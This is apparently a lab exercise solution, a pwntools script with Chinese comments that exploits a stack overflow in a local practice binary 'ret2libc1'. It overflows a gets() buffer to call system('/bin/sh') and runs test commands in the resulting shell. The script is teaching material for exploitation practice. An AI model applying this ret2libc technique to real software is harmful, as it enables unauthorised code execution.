#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 实验2A ret2libc1 —— 程序导入了 system@plt，且 .rodata 自带 "/bin/sh"
# 保护：No PIE / NX enabled / 无 canary
# 漏洞：main 中 gets(esp+0x1c)，溢出偏移 112
# 利用：payload = padding + system@plt + fake_ret + "/bin/sh"
#       x86 cdecl 下参数在栈上紧跟在返回地址之后，system 返回地址填 4 字节占位即可
from pwn import *
import os, sys, time

context(log_level='info', arch='i386', os='linux')
HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.normpath(os.path.join(HERE, '..', 'bin'))
NAME = 'ret2libc1'

OFFSET = 0x70          # 112
SYSTEM_PLT = 0x08048460  # system@plt
BINSH = 0x08048720       # .rodata 中 "/bin/sh"
SHELL_CMD = b'id; echo PWNED; pwd; exit'

def main():
    log.info('target     = %s', os.path.join(BIN, NAME))
    log.info('offset     = %#x (%d)', OFFSET, OFFSET)
    log.info('system@plt = %#x', SYSTEM_PLT)
    log.info('"/bin/sh"  = %#x', BINSH)

    io = process(['./' + NAME], cwd=BIN)
    payload = flat([b'A' * OFFSET, SYSTEM_PLT, b'A' * 4, BINSH])
    log.info('payload = %s', enhex(payload))
    io.sendline(payload)
    time.sleep(0.3)
    io.sendline(SHELL_CMD)
    out = io.recvall(timeout=3)
    sys.stdout.write(out.decode(errors='replace'))
    ok = b'PWNED' in out
    log.success('ret2libc1 调用 system("/bin/sh") 拿到 shell：%s', ok)
    io.close()
    return 0 if ok else 1

if __name__ == '__main__':
    sys.exit(main())
